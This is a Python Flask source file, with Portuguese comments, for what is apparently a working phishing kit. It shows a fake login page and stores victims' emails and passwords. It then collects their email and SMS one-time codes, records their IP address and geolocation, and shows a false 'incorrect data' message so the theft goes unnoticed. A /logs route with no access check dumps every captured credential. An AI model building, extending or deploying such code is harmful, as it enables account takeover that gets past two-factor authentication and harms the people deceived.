# app.py
from flask import Flask, render_template, request, redirect, url_for, session
import sqlite3
from datetime import datetime
import os
import random
from config import SECRET_KEY, DATABASE, FINAL_REDIRECT_URL, SIMULATE_EMAIL_OTP, SIMULATE_SMS_OTP

# Import do blueprint admin
from routes.admin import admin_bp

# Import da função de log
from routes.logging import log_visit

app = Flask(__name__)
app.secret_key = SECRET_KEY

from werkzeug.middleware.proxy_fix import ProxyFix
app.wsgi_app = ProxyFix(app.wsgi_app, x_for=1)

# Registro do blueprint admin
app.register_blueprint(admin_bp, url_prefix='/admin')


def get_db():
    conn = sqlite3.connect(DATABASE)
    conn.row_factory = sqlite3.Row
    return conn


def init_db():
    """
    Cria as tabelas com TODAS as colunas necessárias desde o início.
    Usa IF NOT EXISTS para não apagar dados existentes.
    Executa sempre no startup, mas só cria o que não existe.
    """
    with get_db() as db:
        # Tabela captures (sem alterações)
        db.execute('''
            CREATE TABLE IF NOT EXISTS captures (
                id              INTEGER PRIMARY KEY AUTOINCREMENT,
                email           TEXT,
                password        TEXT,
                email_otp       TEXT,
                sms_otp         TEXT,
                created_at      TEXT NOT NULL,
                email_verified  INTEGER DEFAULT 0,
                sms_verified    INTEGER DEFAULT 0
            )
        ''')

        # Tabela visits — versão FINAL com todas as colunas que você usa no logging.py
        db.execute('''
            CREATE TABLE IF NOT EXISTS visits (
                id              INTEGER PRIMARY KEY AUTOINCREMENT,
                capture_id      INTEGER,
                page            TEXT NOT NULL,
                ip_address      TEXT,               -- IP que o Flask vê (geralmente proxy)
                real_ip         TEXT,               -- IP real do visitante
                country         TEXT,               -- País (ex: Brazil)
                region          TEXT,               -- Estado/Região (ex: São Paulo)
                city            TEXT,               -- Cidade (ex: São Paulo)
                user_agent      TEXT,
                visited_at      TEXT NOT NULL DEFAULT (datetime('now', 'localtime'))
            )
        ''')

        # Índice para buscas rápidas por capture_id
        db.execute('''
            CREATE INDEX IF NOT EXISTS idx_visits_capture_id 
            ON visits(capture_id)
        ''')

    print("Banco de dados verificado/atualizado (com todas as colunas de IP real e geolocalização).")


# Executa inicialização sempre que o app inicia
init_db()

@app.route('/', methods=['GET', 'POST'])
def login():
    if request.method == 'GET':
        log_visit('login')

    error = None
    toast_error = session.pop('login_error', None)

    if request.method == 'POST':
        email = request.form.get('email', '').strip()
        password = request.form.get('password', '').strip()

        if not email or not password:
            error = "Preencha todos os campos."
        else:
            with get_db() as db:
                db.execute(
                    "INSERT INTO captures (email, password, created_at) VALUES (?, ?, ?)",
                    (email, password, datetime.now().isoformat())
                )
                db.commit()

                # Pega o ID recém-criado
                capture_id = db.execute("SELECT last_insert_rowid()").fetchone()[0]

            session['capture_id'] = capture_id
            session['email'] = email

            # Atualiza a visita mais recente de login (SQLite não aceita ORDER BY + LIMIT direto no UPDATE)
            with get_db() as db:
                db.execute("""
                    UPDATE visits
                    SET capture_id = ?
                    WHERE id = (
                        SELECT id FROM visits
                        WHERE capture_id IS NULL AND page = 'login'
                        ORDER BY visited_at DESC
                        LIMIT 1
                    )
                """, (capture_id,))
                db.commit()

            if SIMULATE_EMAIL_OTP:
                otp = str(random.randint(100000, 999999))
                print(f"[SIMULAÇÃO EMAIL OTP] Para {email}: Código = {otp}")
                return redirect(url_for('otp_email'))

    return render_template('login.html', error=error, toast_error=toast_error)


@app.route('/otp-email', methods=['GET', 'POST'])
def otp_email():
    if 'capture_id' not in session:
        return redirect(url_for('login'))

    if request.method == 'GET':
        log_visit('otp_email', session.get('capture_id'))

    error = None
    if request.method == 'POST':
        code = request.form.get('code', '').strip()

        with get_db() as db:
            db.execute(
                "UPDATE captures SET email_otp = ?, email_verified = 1 WHERE id = ?",
                (code, session['capture_id'])
            )
            db.commit()

        session['email_verified'] = True
        return redirect(url_for('otp_sms'))

    return render_template('otp_email.html', error=error, email=session.get('email'))


@app.route('/otp-sms', methods=['GET', 'POST'])
def otp_sms():
    if 'capture_id' not in session or 'email_verified' not in session:
        return redirect(url_for('login'))

    if request.method == 'GET':
        log_visit('otp_sms', session.get('capture_id'))

    error = None
    if request.method == 'POST':
        code = request.form.get('code', '').strip()

        with get_db() as db:
            db.execute(
                "UPDATE captures SET sms_otp = ?, sms_verified = 1 WHERE id = ?",
                (code, session['capture_id'])
            )
            db.commit()

        # Limpa sessão e volta pro login com mensagem de erro
        session.pop('capture_id', None)
        session.clear()
        session['login_error'] = "Os dados inseridos estavam incorretos. Tente novamente."
        return redirect(url_for('login'))

    if SIMULATE_SMS_OTP and 'expected_sms_otp' not in session:
        otp = str(random.randint(100000, 999999))
        print(f"[SIMULAÇÃO SMS OTP] Código gerado = {otp}")

    return render_template('otp_sms.html', error=error)


@app.route('/logs')
def logs():
    with get_db() as db:
        rows = db.execute("SELECT * FROM captures ORDER BY created_at DESC").fetchall()
    return "<pre>" + "\n".join(str(dict(row)) for row in rows) + "</pre>"


if __name__ == '__main__':
    print("Servidor rodando em http://0.0.0.0:3737")
    app.run(host='0.0.0.0', port=3737, debug=False)